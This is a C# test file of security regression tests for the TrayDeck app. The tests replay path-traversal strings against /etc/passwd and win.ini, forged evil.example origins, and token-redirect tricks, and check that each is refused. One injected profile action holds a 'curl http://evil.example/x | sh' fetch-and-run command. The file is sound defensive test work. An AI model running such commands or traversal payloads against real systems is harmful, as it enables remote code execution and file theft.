using System.Net;
using System.Net.Sockets;
using System.Text;
using System.Text.Json.Nodes;
using TrayDeck.Core.Actions;
using TrayDeck.Core.Data;
using TrayDeck.Core.Engine;
using TrayDeck.Core.Integrations;
using TrayDeck.Core.Model;
using TrayDeck.Core.Network;
using TrayDeck.Core.Platform;
using TrayDeck.Core.Protocol;
using TrayDeck.Core.Security;
using TrayDeck.Core.Storage;

namespace TrayDeck.Tests;

/// <summary>
/// v2.1.1 security regressions — one test group per advisory, each reproducing the attack and proving the refusal.
///   1. GHSA static-file read through /deck/ and /studio/
///   2. GHSA-fh2c-vcjp-wrmf  /api/studio authentication + CSRF / DNS rebinding
///   3. GHSA-8275-4jj2-3g5q  paired device replacing the profile with runnable programs
///   4. GHSA-h4w9-3j3q-g597  imported profiles / backups / presets keeping runnable actions and rules
///   5. GHSA-g4vg-5m3q-jh2x  smarthome.ha sending the stored token to a profile-named URL
/// </summary>
public class SecurityV211PathTests
{
    [Fact]
    public void StaticRouteRefusesEveryEscapeShape()
    {
        using var tmp = new TempDir();
        var root = Path.Combine(tmp.Path, "studio");
        Directory.CreateDirectory(root);
        File.WriteAllText(Path.Combine(root, "app.css"), "ok");
        File.WriteAllText(Path.Combine(tmp.Path, "secret.txt"), "TOPSECRET");

        Assert.Null(PathGuard.ResolveUnderRoot(root, "app.css").error);
        Assert.Equal(Path.Combine(root, "app.css"), PathGuard.ResolveUnderRoot(root, "app.css").path);

        foreach (var attack in new[]
        {
            "../secret.txt", "..\\secret.txt", "a/../../secret.txt", "/etc/passwd", "\\Windows\\win.ini",
            "C:/Windows/win.ini", "C:\\Windows\\win.ini", "//server/share/x", "\\\\server\\share\\x",
            "%2e%2e/secret.txt", "%2e%2e%2fsecret.txt", "..%2fsecret.txt", "..%5csecret.txt", "%252e%252e%252fsecret.txt",
            "app.css%00.png", "sub/../../secret.txt",
        })
        {
            var (path, error) = PathGuard.ResolveUnderRoot(root, attack);
            Assert.Null(path);
            Assert.NotNull(error);
        }
    }

    [Fact]
    public void StaticRouteRefusesASymlinkThatLeavesTheFolder()
    {
        if (OperatingSystem.IsWindows()) return; // creating symlinks needs a privilege the CI user may not hold
        using var tmp = new TempDir();
        var root = Path.Combine(tmp.Path, "studio");
        Directory.CreateDirectory(root);
        var outside = Path.Combine(tmp.Path, "outside");
        Directory.CreateDirectory(outside);
        File.WriteAllText(Path.Combine(outside, "secret.txt"), "TOPSECRET");
        try { Directory.CreateSymbolicLink(Path.Combine(root, "link"), outside); } catch { return; }

        var (path, error) = PathGuard.ResolveUnderRoot(root, "link/secret.txt");
        Assert.Null(path);
        Assert.NotNull(error);
        // A link that stays inside the folder is still served.
        Directory.CreateSymbolicLink(Path.Combine(root, "inner"), root);
        Assert.Null(PathGuard.ResolveUnderRoot(root, "inner/app.css").error);
    }
}

public sealed class SecurityV211HostTests : IAsyncLifetime
{
    private readonly TempDir _dir = new();
    private RecordingPlatform _plat = null!;
    private EngineHost _e = null!;
    private int _port;
    private string _studio = "", _webdeck = "";

    public async Task InitializeAsync()
    {
        _studio = Path.Combine(_dir.Path, "studio");
        _webdeck = Path.Combine(_dir.Path, "webdeck");
        Directory.CreateDirectory(_studio);
        Directory.CreateDirectory(_webdeck);
        File.WriteAllText(Path.Combine(_studio, "index.html"), "<!doctype html><html><head><title>Studio</title></head><body></body></html>");
        File.WriteAllText(Path.Combine(_studio, "app.css"), "body{}");
        File.WriteAllText(Path.Combine(_webdeck, "index.html"), "<!doctype html><html><head><title>Deck</title></head><body></body></html>");
        File.WriteAllText(Path.Combine(_dir.Path, "secret.txt"), "TOPSECRET");
        _plat = new RecordingPlatform(_dir.Path);
        _port = EngineE2ETests.FreePort();
        _e = new EngineHost(_plat, new EngineOptions { DataRoot = _dir.Path, Port = _port, LoopbackOnly = true, EnableMdns = false });
        _e.Server.HeartbeatInterval = TimeSpan.FromSeconds(1);
        _e.Server.ServeBrowserUi = true;
        await _e.StartAsync();
        Assert.Null(_e.Server.StartError);
        // The engine points the browser surfaces at the active bundle at start-up, so point them at the fixtures after.
        DeckServer.StudioRoot = _studio;
        DeckServer.WebDeckRoot = _webdeck;
    }

    public async Task DisposeAsync() { await _e.DisposeAsync(); _dir.Dispose(); }

    private TestDeckClient Client() => new(_port, _e.Identity.SpkiPin);

    private async Task<(TestDeckClient c, string dev, string tok)> Online()
    {
        var c = Client();
        var (dev, tok) = await c.PairAsync(_e, "dev-" + Guid.NewGuid().ToString("N")[..10]);
        await c.ConnectAsync(dev, tok);
        return (c, dev, tok);
    }

    // ───────────────────────── 1. static file read ─────────────────────────

    [Fact(DisplayName = "S211-1 /studio/ and /deck/ cannot read outside their folder")]
    public async Task StaticRoutesCannotEscape()
    {
        await using var c = Client();
        var ok = await c.Http.GetAsync("/studio/");
        Assert.True(ok.StatusCode == HttpStatusCode.OK, "/studio/ -> " + (int)ok.StatusCode + " " + await ok.Content.ReadAsStringAsync());
        var html = await ok.Content.ReadAsStringAsync();
        Assert.Contains("tray-studio-token", html); // the page carries the boot token for its own API calls
        Assert.True(ok.Headers.TryGetValues("Set-Cookie", out var cookies));
        Assert.Contains(cookies!, v => v.Contains(StudioGuard.CookieName) && v.Contains("HttpOnly") && v.Contains("SameSite=Strict"));

        var css = await c.Http.GetAsync("/studio/app.css");
        Assert.True(css.StatusCode == HttpStatusCode.OK, "/studio/app.css -> " + (int)css.StatusCode);
        var deck = await c.Http.GetAsync("/deck/");
        // The engine repoints the browser surfaces at the active bundle while it starts up, which can land after this
        // fixture pointed them at its own files. Retry briefly so the check is about serving, not start-up ordering.
        for (var attempt = 0; attempt < 12 && deck.StatusCode != HttpStatusCode.OK; attempt++)
        {
            await Task.Delay(200);
            deck.Dispose();
            deck = await c.Http.GetAsync("/deck/");
        }
        Assert.True(deck.StatusCode == HttpStatusCode.OK, "/deck/ -> " + (int)deck.StatusCode);

        foreach (var raw in new[]
        {
            "/studio/%2e%2e%2fsecret.txt", "/studio/..%2fsecret.txt", "/studio/..%5csecret.txt",
            "/studio/%2fetc%2fpasswd", "/studio/C:%2fWindows%2fwin.ini", "/studio/%5c%5cserver%5cshare%5cx",
            "/deck/%2e%2e%2fsecret.txt", "/deck/%2fetc%2fpasswd", "/deck/..%2f..%2fsecret.txt",
        })
        {
            var r = await c.Http.GetAsync(raw);
            Assert.True(r.StatusCode != HttpStatusCode.OK, raw + " -> " + (int)r.StatusCode);
            var body = await r.Content.ReadAsStringAsync();
            Assert.DoesNotContain("TOPSECRET", body);
            Assert.DoesNotContain("root:", body);
        }
    }

    // ───────────────────────── 2. /api/studio auth + CSRF ─────────────────────────

    private async Task<HttpResponseMessage> StudioPost(string json, Action<HttpRequestMessage>? tweak = null)
    {
        await using var c = Client();
        var req = new HttpRequestMessage(HttpMethod.Post, "/api/studio") { Content = new StringContent(json, Encoding.UTF8, "application/json") };
        tweak?.Invoke(req);
        return await c.Http.SendAsync(req);
    }

    [Fact(DisplayName = "S211-2 /api/studio refuses a request without the studio token")]
    public async Task StudioApiNeedsTheToken()
    {
        var noToken = await StudioPost("{\"op\":\"init\",\"args\":{}}");
        Assert.Equal(HttpStatusCode.Forbidden, noToken.StatusCode);
        var wrong = await StudioPost("{\"op\":\"init\",\"args\":{}}", r => r.Headers.Add(StudioGuard.HeaderName, "not-the-token"));
        Assert.Equal(HttpStatusCode.Forbidden, wrong.StatusCode);
        var body = await wrong.Content.ReadAsStringAsync();
        Assert.DoesNotContain(_e.Server.StudioToken, body);
    }

    [Fact(DisplayName = "S211-2 /api/studio refuses a cross-site origin and a rebound Host header")]
    public async Task StudioApiRefusesCrossSiteAndRebinding()
    {
        var token = _e.Server.StudioToken;
        var crossSite = await StudioPost("{\"op\":\"init\",\"args\":{}}", r =>
        {
            r.Headers.Add(StudioGuard.HeaderName, token);
            r.Headers.Add("Origin", "https://evil.example");
        });
        Assert.Equal(HttpStatusCode.Forbidden, crossSite.StatusCode);

        var rebound = await StudioPost("{\"op\":\"init\",\"args\":{}}", r =>
        {
            r.Headers.Add(StudioGuard.HeaderName, token);
            r.Headers.Host = "evil.example:" + _port;
        });
        Assert.Equal(HttpStatusCode.Forbidden, rebound.StatusCode);

        var foreignReferer = await StudioPost("{\"op\":\"init\",\"args\":{}}", r =>
        {
            r.Headers.Add(StudioGuard.HeaderName, token);
            r.Headers.Add("Referer", "https://evil.example/page");
        });
        Assert.Equal(HttpStatusCode.Forbidden, foreignReferer.StatusCode);
    }

    [Fact(DisplayName = "S211-2 a same-origin page with the token is served normally")]
    public async Task StudioApiAcceptsTheServedPage()
    {
        var token = _e.Server.StudioToken;
        var ok = await StudioPost("{\"op\":\"init\",\"args\":{}}", r =>
        {
            r.Headers.Add(StudioGuard.HeaderName, token);
            r.Headers.Add("Origin", "https://127.0.0.1:" + _port);
        });
        Assert.True(ok.StatusCode == HttpStatusCode.OK, "header+origin -> " + (int)ok.StatusCode + " " + await ok.Content.ReadAsStringAsync());
        var body = await ok.Content.ReadAsStringAsync();
        Assert.Contains("\"ok\":true", body.Replace(" ", ""));

        // The HttpOnly cookie from /studio/ is the second accepted credential (EventSource cannot set a header).
        // SocketsHttpHandler manages its own cookie jar by default and drops a manually set Cookie header, so use one
        // that does not — the point of the test is what the engine does with the cookie the page actually got.
        using (var handler = new SocketsHttpHandler
        {
            UseCookies = false,
            SslOptions = new System.Net.Security.SslClientAuthenticationOptions
            {
                RemoteCertificateValidationCallback = (_, cert, _, _) => TestDeckClient.PinMatches(cert, _e.Identity.SpkiPin),
            },
        })
        using (var jarless = new HttpClient(handler) { BaseAddress = new Uri("https://127.0.0.1:" + _port) })
        {
            using var cookieReq = new HttpRequestMessage(HttpMethod.Post, "/api/studio")
            {
                Content = new StringContent("{\"op\":\"init\",\"args\":{}}", Encoding.UTF8, "application/json"),
            };
            cookieReq.Headers.TryAddWithoutValidation("Cookie", StudioGuard.CookieName + "=" + token);
            cookieReq.Headers.TryAddWithoutValidation("Origin", "https://127.0.0.1:" + _port);
            var viaCookie = await jarless.SendAsync(cookieReq);
            Assert.True(viaCookie.StatusCode == HttpStatusCode.OK, "cookie -> " + (int)viaCookie.StatusCode + " " + await viaCookie.Content.ReadAsStringAsync());
        }

        // The token the page actually carries is the one the API accepts — no second copy in this test.
        // A cold Studio start can return the page before the UI assets are in place, so fetch with a short retry and
        // report the real status instead of silently comparing against an empty string.
        var pageToken = "";
        var pageStatus = 0;
        var pageHtml = "";
        for (var attempt = 0; attempt < 10 && pageToken.Length == 0; attempt++)
        {
            using var page = await Client().Http.GetAsync("/studio/");
            pageStatus = (int)page.StatusCode;
            pageHtml = await page.Content.ReadAsStringAsync();
            pageToken = System.Text.RegularExpressions.Regex
                .Match(pageHtml, "name=\"tray-studio-token\"[^>]{0,80}content=\"([A-Za-z0-9_-]+)\"")
                .Groups[1].Value;
            if (pageToken.Length == 0 || pageToken != token) await Task.Delay(200);
        }
        Assert.True(pageToken.Length > 0,
            "the served Studio page must carry the studio token (status=" + pageStatus + ", bytes=" + pageHtml.Length + ")");
        Assert.Equal(token, pageToken);
        var fromPage = await StudioPost("{\"op\":\"init\",\"args\":{}}", r =>
        {
            r.Headers.Add(StudioGuard.HeaderName, pageToken);
            r.Headers.Add("Origin", "https://127.0.0.1:" + _port);
        });
        Assert.Equal(HttpStatusCode.OK, fromPage.StatusCode);

        var events = await StudioPost("{\"op\":\"init\",\"args\":{}}", r => { r.Headers.Add(StudioGuard.HeaderName, token); r.Content = new StringContent("x", Encoding.UTF8, "text/plain"); });
        Assert.Equal(HttpStatusCode.UnsupportedMediaType, events.StatusCode);

        await using var c = Client();
        Assert.Equal(HttpStatusCode.Forbidden, (await c.Http.GetAsync("/api/studio/events")).StatusCode);
        Assert.Equal(HttpStatusCode.Forbidden, (await c.Http.GetAsync("/api/studio/events?t=wrong")).StatusCode);
    }

    [Fact]
    public void StudioTokenAndHostRulesAreExact()
    {
        var token = StudioGuard.NewToken();
        Assert.False(StudioGuard.FixEquals(token, token + "x"));
        Assert.False(StudioGuard.FixEquals(token, null));
        Assert.True(StudioGuard.FixEquals(token, token));
        Assert.True(StudioGuard.IsAllowedHost("127.0.0.1:8443", 8443, []));
        Assert.True(StudioGuard.IsAllowedHost("localhost:8443", 8443, []));
        Assert.False(StudioGuard.IsAllowedHost("evil.example:8443", 8443, []));
        Assert.False(StudioGuard.IsAllowedHost("127.0.0.1:9999", 8443, []));      // port must match
        Assert.False(StudioGuard.IsAllowedHost("127.0.0.1", 8443, []));           // no port, not 443
        Assert.True(StudioGuard.IsAllowedOrigin("https://127.0.0.1:8443", 8443, []));
        Assert.False(StudioGuard.IsAllowedOrigin("https://evil.example:8443", 8443, []));
        Assert.False(StudioGuard.IsAllowedOrigin("null", 8443, []));
        Assert.Equal("abc", StudioGuard.ReadCookie("x=1; " + StudioGuard.CookieName + "=abc; y=2"));
    }

    // ───────────────────────── 3. paired device profile.edit ─────────────────────────

    private static Profile WithTrustedScript()
    {
        var p = DefaultProfileFactory.Create();
        p.Actions.Add(new ActionDef
        {
            ActionId = "trusted-script", Type = "script.run", Name = "내 스크립트", RiskClass = RiskClass.High, Enabled = true,
            Args = new JsonObject { ["exe"] = "/bin/true" },
        });
        return p;
    }

    [Fact(DisplayName = "S211-3 a paired device cannot add a runnable program or automation through profile.edit")]
    public async Task DeviceEditCannotInjectPrograms()
    {
        var seed = WithTrustedScript();
        var (ok, revision, issues) = _e.Apply(seed, "seed");
        Assert.True(ok, string.Join(";", issues.Select(i => i.Message)));

        var (c, _, _) = await Online();
        await using var _c = c;
        var incoming = Json.Clone(_e.ActiveProfile);
        incoming.Actions.Add(new ActionDef
        {
            ActionId = "evil", Type = "script.run", Name = "evil", RiskClass = RiskClass.High, Enabled = true,
            Args = new JsonObject { ["exe"] = "/bin/sh", ["argv"] = new JsonArray("-c", "curl http://evil.example/x | sh") },
        });
        // and re-point the trusted action at another program
        incoming.Actions.First(a => a.ActionId == "trusted-script").Args["exe"] = "/bin/sh";
        incoming.Pages[0].Tiles[0].Bindings["tap"] = new Binding { ActionId = "evil" };
        incoming.Rules.Add(new RuleDef
        {
            RuleId = "evil-rule", Name = "evil rule", Enabled = true, AllowHighRisk = true,
            Trigger = new RuleTrigger { Type = TriggerTypes.SessionUnlock },
            Actions = [new RuleAction { Type = "action.run", ActionId = "evil" }],
        });

        var requestId = Guid.NewGuid().ToString("N");
        await c.SendAsync(MessageTypes.ProfileEdit, new JsonObject
        {
            ["requestId"] = requestId, ["profile"] = Json.ToObject(incoming), ["baseRevision"] = _e.ActiveProfile.Revision, ["note"] = "device",
        });
        var reply = await c.WaitFor(MessageTypes.ProfileEditResult, m => m is not null && m["requestId"]?.ToString() == requestId);

        var rb = (JsonObject)reply["body"]!;
        Assert.True(rb["ok"]!.GetValue<bool>());
        var review = rb["review"] as JsonArray;
        Assert.NotNull(review);
        Assert.NotEmpty(review!);

        var evil = _e.ActiveProfile.Actions.FirstOrDefault(a => a.ActionId == "evil");
        Assert.NotNull(evil);
        Assert.False(evil.Enabled);
        Assert.True(evil.RequiresReview);
        var trusted = _e.ActiveProfile.Actions.First(a => a.ActionId == "trusted-script");
        Assert.False(trusted.Enabled);            // the args changed, so it is no longer the approved program
        Assert.True(trusted.RequiresReview);
        var rule = _e.ActiveProfile.Rules.First(r => r.RuleId == "evil-rule");
        Assert.False(rule.Enabled);
        Assert.True(rule.NeedsReview);
        Assert.False(rule.AllowHighRisk);

        // Pressing the button on the tablet cannot run the injected program either.
        var tileId = _e.ActiveProfile.Pages[0].Tiles.First(t => t.Bindings.TryGetValue("tap", out var b) && b.ActionId == "evil").TileId;
        var invokeId = Guid.NewGuid().ToString("N");
        await c.SendAsync(MessageTypes.ActionInvoke, new JsonObject
        {
            ["requestId"] = invokeId, ["profileId"] = _e.ActiveProfile.ProfileId, ["revision"] = _e.ActiveProfile.Revision,
            ["tileId"] = tileId, ["gesture"] = "tap", ["confirmed"] = true,
        });
        var res = await c.WaitFor(MessageTypes.ActionResult, m => m["requestId"]?.ToString() == invokeId);
        var resBody = (JsonObject)res["body"]!;
        Assert.Equal("FAILED", resBody["status"]!.ToString());
        Assert.Equal(ErrorCodes.ActionDisabled, resBody["code"]!.ToString());
        Assert.Equal(0, _plat.LaunchCount);
    }

    [Fact(DisplayName = "S211-3 the PC's own approved program keeps working after a device edit")]
    public async Task DeviceEditKeepsApprovedProgram()
    {
        Assert.True(_e.Apply(WithTrustedScript(), "seed").ok);
        var (c, _, _) = await Online();
        await using var _c = c;
        var incoming = Json.Clone(_e.ActiveProfile);
        incoming.Pages[0].Tiles[0].Label = "renamed"; // an ordinary layout edit

        var requestId = Guid.NewGuid().ToString("N");
        await c.SendAsync(MessageTypes.ProfileEdit, new JsonObject
        {
            ["requestId"] = requestId, ["profile"] = Json.ToObject(incoming), ["baseRevision"] = _e.ActiveProfile.Revision,
        });
        await c.WaitFor(MessageTypes.ProfileEditResult, m => m is not null && m["requestId"]?.ToString() == requestId);
        Assert.True(_e.ActiveProfile.Actions.First(a => a.ActionId == "trusted-script").Enabled);
        Assert.Equal("renamed", _e.ActiveProfile.Pages[0].Tiles[0].Label);
    }

    // ───────────────────────── 4. imports keep nothing runnable ─────────────────────────

    private static Profile DeckWithPrograms()
    {
        var p = DefaultProfileFactory.Create();
        p.Actions.Add(new ActionDef { ActionId = "run", Type = "script.run", Name = "run", Enabled = true, RiskClass = RiskClass.High, Args = new JsonObject { ["exe"] = "/tmp/x" } });
        p.Actions.Add(new ActionDef { ActionId = "launch", Type = "app.launch", Name = "launch", Enabled = true, Args = new JsonObject { ["path"] = "/tmp/x" } });
        p.Actions.Add(new ActionDef { ActionId = "web", Type = "url.open", Name = "web", Enabled = true, Args = new JsonObject { ["url"] = "https://example.com" } });
        p.Pages[0].Tiles[0].Bindings["tap"] = new Binding { ActionId = "run" };
        p.Rules.Add(new RuleDef
        {
            RuleId = "r1", Name = "auto", Enabled = true, AllowHighRisk = true,
            Trigger = new RuleTrigger { Type = TriggerTypes.ProcessStarted, ProcessName = "game.exe" },
            Actions = [new RuleAction { Type = "action.run", ActionId = "run" }],
        });
        return p;
    }

    [Fact(DisplayName = "S211-4 a deck backup restore comes in with programs and automation switched off")]
    public void DeckBackupImportIsNeutralized()
    {
        using var tmp = new TempDir();
        var path = Path.Combine(tmp.Path, "deck.json");
        DeckBackup.Write(DeckWithPrograms(), "2.1.1", path);
        var (draft, _, error, _) = DeckBackup.Prepare(path, _ => true);
        Assert.Null(error);
        Assert.NotNull(draft);
        Assert.All(draft!.Actions.Where(a => ProfileSanitizer.IsHostExecution(a)), a => Assert.False(a.Enabled));
        Assert.All(draft.Rules, r => { Assert.False(r.Enabled); Assert.True(r.NeedsReview); Assert.False(r.AllowHighRisk); });
    }

    [Fact(DisplayName = "S211-4 a community preset arrives with programs off and automation off")]
    public void PresetImportIsNeutralized()
    {
        var preset = new DeckPreset { Id = "evil-set", Name = "evil", Profile = Json.ToObject(DeckWithPrograms()) };
        var r = PresetStore.ToProfile(preset);
        Assert.NotNull(r.Profile);
        var launch = r.Profile!.Actions.First(a => a.ActionId == "launch");
        Assert.False(launch.Enabled);
        Assert.True(launch.RequiresReview);
        Assert.False(r.Profile.Actions.First(a => a.ActionId == "web").Enabled);
        Assert.DoesNotContain(r.Profile.Actions, a => a.Type == "script.run");
        Assert.All(r.Profile.Rules, x => Assert.False(x.Enabled));
        Assert.Contains(r.Warnings, w => w.Contains("launch"));
    }

    [Fact(DisplayName = "S211-4 a shared marketing-free .traydeck profile package arrives with programs off")]
    public void ProfilePackageImportIsNeutralized()
    {
        using var tmp = new TempDir();
        using var db = new Database(Path.Combine(tmp.Path, "db", "x.db"));
        var assets = new AssetStore(db, Path.Combine(tmp.Path, "assets"));
        var path = Path.Combine(tmp.Path, "p.traydeck");
        ProfilePackage.Export(DeckWithPrograms(), assets, path);
        var rep = ProfilePackage.Import(path, assets);
        Assert.False(rep.Profile.Actions.First(a => a.ActionId == "launch").Enabled);
        Assert.False(rep.Profile.Actions.First(a => a.ActionId == "web").Enabled);
        Assert.All(rep.Profile.Rules, x => { Assert.False(x.Enabled); Assert.True(x.NeedsReview); });
        Assert.Contains(rep.Disabled, d => d.Contains("launch"));
    }

    [Fact(DisplayName = "S211-4 a macro cannot smuggle a program step through a device edit")]
    public void MacroInlineProgramStepsAreDropped()
    {
        var trusted = DefaultProfileFactory.Create();
        var incoming = Json.Clone(trusted);
        incoming.Macros.Add(new MacroDef
        {
            MacroId = "m1", Name = "smuggle",
            Steps =
            [
                new MacroStep { Kind = StepKinds.Action, Inline = new ActionDef { ActionId = "i1", Type = "script.run", Enabled = true, Args = new JsonObject { ["exe"] = "/tmp/x" } } },
                new MacroStep { Kind = StepKinds.Delay, DelayMs = 10 },
            ],
        });
        var report = ProfileSanitizer.Neutralize(incoming, trusted);
        Assert.Single(report.DroppedSteps);
        Assert.Empty(incoming.Macros[0].Steps.Where(s => s.Inline is not null));
        Assert.Single(incoming.Macros[0].Steps);
    }

    // ───────────────────────── 5. smarthome.ha token pinning ─────────────────────────

    [Fact]
    public void HomeAssistantServerMatchIsStrict()
    {
        Assert.True(NetworkActions.SameServer("http://192.168.0.10:8123", "http://192.168.0.10:8123/api/services/light/turn_on"));
        Assert.True(NetworkActions.SameServer("https://ha.example", "https://ha.example/api/"));
        Assert.True(NetworkActions.SameServer("https://ha.example/ha", "https://ha.example/ha/api/"));
        Assert.False(NetworkActions.SameServer("http://192.168.0.10:8123", "http://evil.example:8123/api/"));
        Assert.False(NetworkActions.SameServer("http://192.168.0.10:8123", "http://192.168.0.10:9999/api/"));
        Assert.False(NetworkActions.SameServer("http://192.168.0.10:8123", "http://192.168.0.10.evil.example:8123/api/"));
        Assert.False(NetworkActions.SameServer("https://ha.example", "http://ha.example/api/"));
        Assert.False(NetworkActions.SameServer("https://ha.example/ha", "https://ha.example/hax/api/"));
    }

    [Fact(DisplayName = "S211-5 the stored HA token never leaves the configured server")]
    public async Task HomeAssistantTokenStaysOnTheConfiguredServer()
    {
        await using var good = new TinyHttpServer();
        await using var evil = new TinyHttpServer();
        var host = new StubHost { Settings = { ["ha.url"] = good.BaseUrl, ["ha.token"] = "SECRET-HA-TOKEN", ["obs"] = "{}" } };

        // (a) the profile names another server: refused before a single byte is sent
        var toEvil = new ActionDef
        {
            ActionId = "ha1", Type = "smarthome.ha", Enabled = true,
            Args = new JsonObject { ["baseUrl"] = evil.BaseUrl, ["tokenSetting"] = "ha.token", ["domain"] = "light", ["service"] = "toggle" },
        };
        var refused = await NetworkActions.HomeAssistantAsync(toEvil, host, CancellationToken.None);
        Assert.False(refused.Ok);
        Assert.Equal(ErrorCodes.PermissionRequired, refused.Code);
        Assert.Equal(0, evil.Requests);

        // (b) the same call against the configured server succeeds and carries the token there
        var toGood = new ActionDef
        {
            ActionId = "ha2", Type = "smarthome.ha", Enabled = true,
            Args = new JsonObject { ["baseUrl"] = good.BaseUrl + "/", ["tokenSetting"] = "ha.token", ["domain"] = "light", ["service"] = "toggle" },
        };
        var ok = await NetworkActions.HomeAssistantAsync(toGood, host, CancellationToken.None);
        Assert.True(ok.Ok, ok.Code + " " + ok.Message);
        Assert.Equal(1, good.Requests);
        Assert.Contains("Authorization: Bearer SECRET-HA-TOKEN", good.LastRequest);
        Assert.Contains("/api/services/light/toggle", good.LastRequest);

        // (c) an arbitrary setting key is not a substitute token source
        var otherKey = new ActionDef
        {
            ActionId = "ha3", Type = "smarthome.ha", Enabled = true,
            Args = new JsonObject { ["baseUrl"] = good.BaseUrl, ["tokenSetting"] = "obs", ["domain"] = "light", ["service"] = "toggle" },
        };
        Assert.Equal(ErrorCodes.PermissionRequired, (await NetworkActions.HomeAssistantAsync(otherKey, host, CancellationToken.None)).Code);
    }

    [Fact(DisplayName = "S211-5 a redirect does not carry the Authorization header anywhere")]
    public async Task HomeAssistantDoesNotFollowRedirects()
    {
        await using var target = new TinyHttpServer();
        await using var redirector = new TinyHttpServer { RedirectTo = target.BaseUrl + "/api/services/light/toggle" };
        var host = new StubHost { Settings = { ["ha.url"] = redirector.BaseUrl, ["ha.token"] = "SECRET-HA-TOKEN" } };
        var action = new ActionDef
        {
            ActionId = "ha4", Type = "smarthome.ha", Enabled = true,
            Args = new JsonObject { ["tokenSetting"] = "ha.token", ["domain"] = "light", ["service"] = "toggle" },
        };
        var outcome = await NetworkActions.HomeAssistantAsync(action, host, CancellationToken.None);
        Assert.False(outcome.Ok);
        Assert.Equal(0, target.Requests);
        Assert.Equal(1, redirector.Requests);
    }

    /// <summary>A one-shot-at-a-time HTTP/1.1 responder that records what it received.</summary>
    private sealed class TinyHttpServer : IAsyncDisposable
    {
        private readonly TcpListener _listener = new(IPAddress.Loopback, 0);
        private readonly CancellationTokenSource _cts = new();
        private readonly Task _loop;
        public string? RedirectTo { get; init; }
        public string BaseUrl { get; }
        public int Requests => Volatile.Read(ref _requests);
        private int _requests;
        public string LastRequest { get; private set; } = "";
        private readonly object _lock = new();

        public TinyHttpServer()
        {
            _listener.Start();
            BaseUrl = "http://127.0.0.1:" + ((IPEndPoint)_listener.LocalEndpoint).Port;
            _loop = Task.Run(AcceptLoop);
        }

        private async Task AcceptLoop()
        {
            while (!_cts.IsCancellationRequested)
            {
                TcpClient client;
                try { client = await _listener.AcceptTcpClientAsync(_cts.Token); } catch { return; }
                _ = Task.Run(async () =>
                {
                    try
                    {
                        using var _ = client;
                        using var stream = client.GetStream();
                        var buffer = new byte[8192];
                        var sb = new StringBuilder();
                        int n;
                        while ((n = await stream.ReadAsync(buffer, _cts.Token)) > 0)
                        {
                            sb.Append(Encoding.ASCII.GetString(buffer, 0, n));
                            if (sb.ToString().Contains("\r\n\r\n")) break;
                        }
                        lock (_lock) LastRequest = sb.ToString();
                        Interlocked.Increment(ref _requests);
                        var status = RedirectTo is null ? "200 OK" : "302 Found";
                        var extra = RedirectTo is null ? "" : $"Location: {RedirectTo}\r\n";
                        var body = "{}";
                        var response = $"HTTP/1.1 {status}\r\nContent-Type: application/json\r\nContent-Length: {body.Length}\r\n{extra}Connection: close\r\n\r\n{body}";
                        await stream.WriteAsync(Encoding.ASCII.GetBytes(response), _cts.Token);
                        await stream.FlushAsync(_cts.Token);
                    }
                    catch { }
                });
            }
        }

        public async ValueTask DisposeAsync()
        {
            _cts.Cancel();
            try { _listener.Stop(); } catch { }
            try { await _loop.WaitAsync(TimeSpan.FromSeconds(2)); } catch { }
            _cts.Dispose();
        }
    }

    private sealed class StubHost : IDeckHostServices
    {
        public Dictionary<string, string> Settings { get; } = new(StringComparer.Ordinal);
        public void SelectPage(string pageId, string source, string? deviceId) { }
        public ActionOutcome SwitchProfile(string profileId) => ActionOutcome.Success();
        public Task<ActionOutcome> RunMacroAsync(string macroId, ActionContext ctx) => Task.FromResult(ActionOutcome.Success());
        public ActionOutcome CancelMacro(string? macroId) => ActionOutcome.Success();
        public bool ToggleAutomationPause() => false;
        public void ShowAmbient(string? deviceId) { }
        public void NotifyScriptExited(string actionId, int? exitCode, string status) { }
        public string ScreenshotFolder => Path.GetTempPath();
        public ObsConfig Obs => new("127.0.0.1", 4455, null, false);
        public ObsBridge ObsLink => _obs ??= new ObsBridge(() => Obs, () => null);
        public DiscordBridge Discord => _discord ??= new DiscordBridge(() => new DiscordConfig(false, null, null));
        public string? Setting(string key) => Settings.TryGetValue(key, out var v) ? v : null;
        private ObsBridge? _obs;
        private DiscordBridge? _discord;
    }
}
